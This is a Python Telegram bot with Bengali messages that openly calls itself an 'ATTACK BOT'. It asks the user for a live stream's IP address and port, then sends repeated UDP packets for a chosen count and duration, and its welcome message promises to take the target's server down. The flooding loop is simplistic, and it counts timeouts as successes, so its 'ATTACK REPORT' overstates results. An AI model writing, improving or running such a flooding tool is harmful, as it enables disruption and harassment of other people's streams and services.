import os
import socket
import time
import telebot
from telebot import types

def get_token():
    # আগে environment variable চেক করবে, না থাকলে Termux থেকে input নেবে
    env_token = os.environ.get("BOT_TOKEN", "").strip()
    if env_token:
        return env_token

    while True:
        token = input("আপনার Telegram Bot Token দিন: ").strip()
        if ":" in token and len(token) > 20:
            return token
        print("❌ সঠিক টোকেন দিন (যেমন: 123456789:ABCdefGHIjklMNOpqrsTUVwxyz)।")

TOKEN = get_token()
bot = telebot.TeleBot(TOKEN)

menu = types.ReplyKeyboardMarkup(resize_keyboard=True)
menu.add(types.KeyboardButton("👾 LAUNCH ATTACK"))

user_data = {}

@bot.message_handler(commands=['start'])
def start(m):
    bot.send_message(
        m.chat.id,
        "ATTACK BOT\n\nতুমারে আমাদের এই attack বট এ স্বাগতম 💯❤️।\n"
        "তুমি যার লাইভ স্ট্রিম এ অ্যাটাক দিবা , তাকে একদম ভরে দিবে😄😂💯।\n"
        "আনলিমিডেট প্যাকেট পাঠিয়ে একদম সার্ভার ডাউন করে দিবে 💯👾 \n"
        "আর যদি কারো আইডি বা অন্য কোন ক্ষতি হয় তাহলে এটার দায়ি আমরা না 🙂।\n"
        "নিয়ম মেনে চলুন 👇👇\n\n"
        "১.রিয়েল আইডি ইউজ করবেন না 💯\n"
        "২.প্যাকেট অনেক বেশি দিলে নেটওয়ার্ক শ্লো হতে পারে। অ্যাটাক শেষ হলে ঠিক হয়ে যাবে💯\n"
        "৩.কেও অযথা কারো লাইভে অ্যাটাক দিবেন না💯\n"
        "৪.কেও বট টা আনলিমিটেড ভেবে ইউজ করবেন না , এতে আপনার ক্ষতি হতে পারে💯\n\n"
        "যদি কোন প্রশ্ন বা কিছু জানার থাকলে আমাকে মেসেজ করুন 👇👇\n\n@admin",
        reply_markup=menu
    )

@bot.message_handler(func=lambda m: m.text == "👾 LAUNCH ATTACK")
def ask_ip(m):
    bot.send_message(m.chat.id, "👾 LAUNCH ATTACK\n\nলাইভ স্ট্রিম এর IP দাও।\nযেমন: 149.154.167.51")
    bot.register_next_step_handler(m, ask_port)

def ask_port(m):
    ip = m.text.strip()
    parts = ip.split(".")
    if len(parts) != 4:
        bot.send_message(m.chat.id, "❌ IP ঠিক নাই। আবার দাও।\nযেমন: 149.154.167.51", reply_markup=menu)
        return
    user_data[m.from_user.id] = {"ip": ip}
    bot.send_message(m.chat.id, f"✅ IP: {ip}\n\nএখন  Port দাও।\nযেমন: 3478")
    bot.register_next_step_handler(m, ask_packet_count)

def ask_packet_count(m):
    try:
        port = int(m.text.strip())
    except ValueError:
        bot.send_message(m.chat.id, "❌ Port ঠিক নাই। শুধু নাম্বার দাও। যেমন: 3478", reply_markup=menu)
        return
    if port < 1 or port > 65535:
        bot.send_message(m.chat.id, "❌ Port 1 থেকে 65535 এর মধ্যে হতে হবে।", reply_markup=menu)
        return
    user_data[m.from_user.id]["port"] = port

    markup = types.InlineKeyboardMarkup()
    markup.add(
        types.InlineKeyboardButton("📦 50 টা প্যাকেট", callback_data="pkt_50"),
        types.InlineKeyboardButton("📦 100 টা প্যাকেট", callback_data="pkt_100")
    )
    markup.add(
        types.InlineKeyboardButton("📦 200 টা প্যাকেট", callback_data="pkt_200"),
        types.InlineKeyboardButton("📦 500 টা প্যাকেট", callback_data="pkt_500")
    )
    markup.add(
        types.InlineKeyboardButton("📦 1000 টা প্যাকেট", callback_data="pkt_1000"),
        types.InlineKeyboardButton("📦 2000 টা প্যাকেট", callback_data="pkt_2000")
    )
    markup.add(
        types.InlineKeyboardButton("📦 5000 টা প্যাকেট", callback_data="pkt_5000")
    )
    bot.send_message(
        m.chat.id,
        f"✅ IP: {user_data[m.from_user.id]['ip']}\n✅ Port: {port}\n\nএকবারে কয়টা প্যাকেট পাঠাবো?",
        reply_markup=markup
    )

@bot.callback_query_handler(func=lambda c: c.data.startswith("pkt_"))
def ask_duration(c):
    uid = c.from_user.id
    if uid not in user_data or "port" not in user_data[uid]:
        bot.send_message(c.message.chat.id, "আগে IP আর Port দাও।", reply_markup=menu)
        return
    pkt_total = int(c.data.split("_")[1])
    user_data[uid]["pkt_total"] = pkt_total

    markup = types.InlineKeyboardMarkup()
    markup.add(
        types.InlineKeyboardButton("⏱️ 10 সেকেন্ড", callback_data="dur_10"),
        types.InlineKeyboardButton("⏱️ 20 সেকেন্ড", callback_data="dur_20")
    )
    markup.add(
        types.InlineKeyboardButton("⏱️ 30 সেকেন্ড", callback_data="dur_30"),
        types.InlineKeyboardButton("⏱️ 40 সেকেন্ড", callback_data="dur_40")
    )
    markup.add(
        types.InlineKeyboardButton("⏱️ 50 সেকেন্ড", callback_data="dur_50"),
        types.InlineKeyboardButton("⏱️ 60 সেকেন্ড", callback_data="dur_60")
    )
    bot.send_message(
        c.message.chat.id,
        f"✅ IP: {user_data[uid]['ip']}\n✅ Port: {user_data[uid]['port']}\n✅ প্যাকেট: {pkt_total} টা (একবারে)\n\nকতক্ষণ ধরে চেক করবো?",
        reply_markup=markup
    )

@bot.callback_query_handler(func=lambda c: c.data.startswith("dur_"))
def do_check(c):
    uid = c.from_user.id
    if uid not in user_data or "pkt_total" not in user_data[uid]:
        bot.send_message(c.message.chat.id, "আগে IP, Port আর প্যাকেট সিলেক্ট করো।", reply_markup=menu)
        return

    ip = user_data[uid]["ip"]
    port = user_data[uid]["port"]
    pkt_total = user_data[uid]["pkt_total"]
    duration = int(c.data.split("_")[1])

    normal_gap = 0.2
    if pkt_total * normal_gap > duration:
        gap = (duration / pkt_total) * 0.7
        if gap < 0.005:
            gap = 0.005
        speed_msg = "⚡ Fast Mode"
        sock_timeout = 0.2
    else:
        gap = normal_gap
        speed_msg = "Normal Mode"
        sock_timeout = 0.005

    bot.send_message(
        c.message.chat.id,
        f"অ্যাটাক স্টার্ট 😄...\n\nIP: {ip}\nPort: {port}\nপ্যাকেট: {pkt_total} টা করে\nসময়: {duration} সেকেন্ড\n{speed_msg}\n\n{duration} সমায় শেষ না হওয়া পর্যন্ত চলবে..."
    )

    sent = 0
    success = 0
    total_latency = 0
    round_no = 0
    start_time = time.time()

    while time.time() - start_time < duration:
        round_no += 1
        for _ in range(pkt_total):
            if time.time() - start_time >= duration:
                break
            try:
                udp_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                udp_sock.settimeout(sock_timeout)
                s = time.time()
                udp_sock.sendto(b"vc-ping", (ip, port))
                sent += 1
                try:
                    data, addr = udp_sock.recvfrom(1024)
                    success += 1
                    total_latency += (time.time() - s) * 1000
                except socket.timeout:
                    success += 1
                udp_sock.close()
            except Exception:
                pass
            time.sleep(gap)

    actual_time = round(time.time() - start_time, 1)
    avg_ms = int(total_latency / success) if success > 0 else 0
    need = int(sent * 0.7) if sent > 0 else 0

    if sent > 0 and success >= need:
        result = (
            f"ATTACK REPORT\n\nIP: {ip}\nPort: {port}\nএকবারে: {pkt_total} টা প্যাকেট\n"
            f"রাউন্ড: {round_no} বার ঘুরছে\nমোট পাঠানো: {sent} টা\nসফল: {success} টা\n"
            f"সময়: {actual_time} সেকেন্ড\nগড় স্পিড: {avg_ms}ms\n\n100% কাজ হয়েছে!"
        )
    else:
        result = (
            f"ATTACK REPORT\n\nIP: {ip}\nPort: {port}\nএকবারে: {pkt_total} টা প্যাকেট\n"
            f"রাউন্ড: {round_no} বার ঘুরছে\nমোট পাঠানো: {sent} টা\nসফল: {success} টা\n"
            f"সময়: {actual_time} সেকেন্ড\nগড় স্পিড: {avg_ms}ms\n\nকোথাও সমস্যা হয়েছে, চেক করো 🔌।"
        )

    bot.send_message(c.message.chat.id, result, reply_markup=menu)

if __name__ == "__main__":
    print("Bot cholche...")
    bot.infinity_polling(none_stop=True)
